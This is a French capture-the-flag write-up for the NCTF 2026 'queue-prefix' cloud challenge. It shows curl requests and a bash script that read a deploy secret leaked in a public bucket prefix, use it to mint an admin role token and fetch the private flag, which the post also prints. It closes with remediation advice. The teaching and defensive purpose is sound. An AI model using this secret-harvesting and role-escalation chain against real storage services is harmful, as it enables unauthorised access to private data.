---
title: "NCTF 2026 : queue-prefix (escalade de rôle cloud)"
description: "Un préfixe public, un identifiant qui fuit, puis une escalade de rôle dans un stockage de type S3."
date: 2026-11-30 12:40:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, cloud]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Cloud (hard, 423 pts) |
| **Flag** | `NCTF{f7cddca0992df30888bc633f}` |
| **Résolu par** | **5KY11D01** |

---

![queue-prefix : aperçu](/assets/img/posts/nctf/nctf-queue-prefix-01-brief.svg){: .shadow .rounded-10 }


### Write-up de queue-prefix

L'énoncé dit : « Préfixe public -> credential fuité -> escalade de rôle. Le flag de cette instance se trouve sur le système de fichiers du service. » Le service imite un stockage objet de type S3 (un magasin clé-valeur où chaque objet a une clé façon chemin, rangée par préfixe : `public/`, `private/`). Le flag est sous `private/`, qu'un visiteur anonyme ne peut pas lister, et tout le challenge est une chaîne de deux failles : un secret de déploiement laissé dans le préfixe public, puis une route qui fabrique des jetons de rôle en faisant confiance à ce secret.

> L'URL d'instance ci-dessous (`...t.ctf.tg`) est propre à chaque joueur et éphémère ; la tienne serait différente.
{: .prompt-info }

#### Étape 1 : découvrir l'API

```bash
curl -s https://pvklcxtrmkj3f4ym.t.ctf.tg/
```

```json
{"service":"queue-prefix object store","routes":["/list","/get","/assume"],"hint":"objects are namespaced by prefix (public/, private/)"}
```

Trois routes : `/list`, `/get`, `/assume`. Le flag est probablement sous `private/`.

#### Étape 2 : lister le préfixe public

```bash
curl -s "https://pvklcxtrmkj3f4ym.t.ctf.tg/list?prefix=public/"
```

```json
{"prefix":"public/","keys":["public/index.html","public/readme.txt","public/deploy_notes.txt"]}
```

`public/deploy_notes.txt` attire l'attention : les notes de déploiement contiennent souvent des secrets laissés par les développeurs. Lister `private/` confirme que c'est bloqué pour le rôle anonyme :

```json
{"error":"forbidden: role 'anonymous' cannot list prefix 'private/'"}
```

#### Étape 3 : lire le fichier qui fuit le secret

```bash
curl -s "https://pvklcxtrmkj3f4ym.t.ctf.tg/get?key=public/deploy_notes.txt"
```

```json
{"key":"public/deploy_notes.txt","value":"Deployment checklist:\n- rotate keys monthly\n- deploy_secret=s3cr3t_d3pl0y_9f2a1c (used by /assume to mint role tokens)\n- TODO: move this file out of public/ before launch\n"}
```

Le fichier fuite `deploy_secret=s3cr3t_d3pl0y_9f2a1c` et précise même que ce secret sert à `/assume` pour fabriquer des jetons de rôle. Le développeur a noté un TODO pour le sortir de `public/`, mais l'a oublié. C'est la faille.

#### Étape 4 : endosser le rôle admin (escalade)

```bash
curl -s -X POST "https://pvklcxtrmkj3f4ym.t.ctf.tg/assume" \
  -H "Content-Type: application/json" \
  -d '{"deploy_secret":"s3cr3t_d3pl0y_9f2a1c","role":"admin"}'
```

```json
{"role":"admin","role_token":"eyJyb2xlIjoiYWRtaW4i...c0ffee...","expires_in":900}
```

On reçoit un `role_token` admin valable 900 secondes.

#### Étapes 5-6 : lister et lire le flag privé avec le jeton

```bash
curl -s "https://pvklcxtrmkj3f4ym.t.ctf.tg/list?prefix=private/" \
  -H "X-Role-Token: eyJyb2xlIjoiYWRtaW4i...c0ffee..."
# {"prefix":"private/","keys":["private/config.json","private/flag"]}

curl -s "https://pvklcxtrmkj3f4ym.t.ctf.tg/get?key=private/flag" \
  -H "X-Role-Token: eyJyb2xlIjoiYWRtaW4i...c0ffee..."
# {"key":"private/flag","value":"NCTF{f7cddca0992df30888bc633f}"}
```

**Flag :** `NCTF{f7cddca0992df30888bc633f}`

#### Script tout-en-un

```bash
#!/bin/bash
U="https://pvklcxtrmkj3f4ym.t.ctf.tg"   # <-- ton instance

SECRET=$(curl -s "$U/get?key=public/deploy_notes.txt" \
  | grep -oE 'deploy_secret=[^ "]+' | cut -d= -f2)

TOKEN=$(curl -s -X POST "$U/assume" -H "Content-Type: application/json" \
  -d "{\"deploy_secret\":\"$SECRET\",\"role\":\"admin\"}" \
  | grep -oE '"role_token":"[^"]+"' | cut -d'"' -f4)

curl -s "$U/get?key=private/flag" -H "X-Role-Token: $TOKEN"; echo
```

#### La logique et les failles

Le service modélise un stockage objet de type S3 où `public/` est lisible par tous et `private/` réservé aux admins. Deux failles s'enchaînent. La première est une **fuite de données sensibles** : un fichier de notes de déploiement contenant `deploy_secret` a été laissé dans `public/`, accessible sans aucune authentification. La seconde est un **mauvais contrôle d'accès combiné à une escalade de privilèges** : `/assume` fabrique un jeton admin pour quiconque présente ce secret, sans autre vérification (pas d'identité d'utilisateur, pas de restriction d'usage). Le secret aurait dû rester côté serveur ; au lieu de ça il était publiquement lisible, ce qui transforme n'importe quel visiteur anonyme en administrateur. C'est le motif classique du cloud : une donnée sensible oubliée dans un bucket « public ».

#### Comment corriger toutes les failles

- **Ne jamais stocker de secret dans une zone publique.** Les secrets vont dans un gestionnaire de secrets dédié (Vault, un gestionnaire de secrets cloud, des variables d'environnement serveur), jamais dans un objet servi aux clients.
- **Classer et scanner les buckets.** « Deny by default » : tout est privé par défaut, seuls des objets explicitement marqués publics le sont, et on scanne le contenu public à la recherche de motifs sensibles (`secret`, `password`, `token`, clés privées).
- **Durcir `/assume`.** Un secret de déploiement ne doit pas frapper des jetons admin à la demande. L'octroi d'un rôle doit exiger une authentification forte de l'appelant, être limité à des identités précises (allow-list), journalisé et audité. Idéalement, le secret de déploiement n'est jamais exposé à un client et `/assume` n'est accessible qu'en interne.
- **Moindre privilège.** Le rôle par défaut (anonyme) ne doit lire que ce dont il a strictement besoin, et les jetons doivent être de courte durée (c'était déjà le cas, 900 s) et liés à une identité vérifiée, pour qu'un simple secret volé ne suffise pas.


![queue-prefix : exécution](/assets/img/posts/nctf/nctf-queue-prefix-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
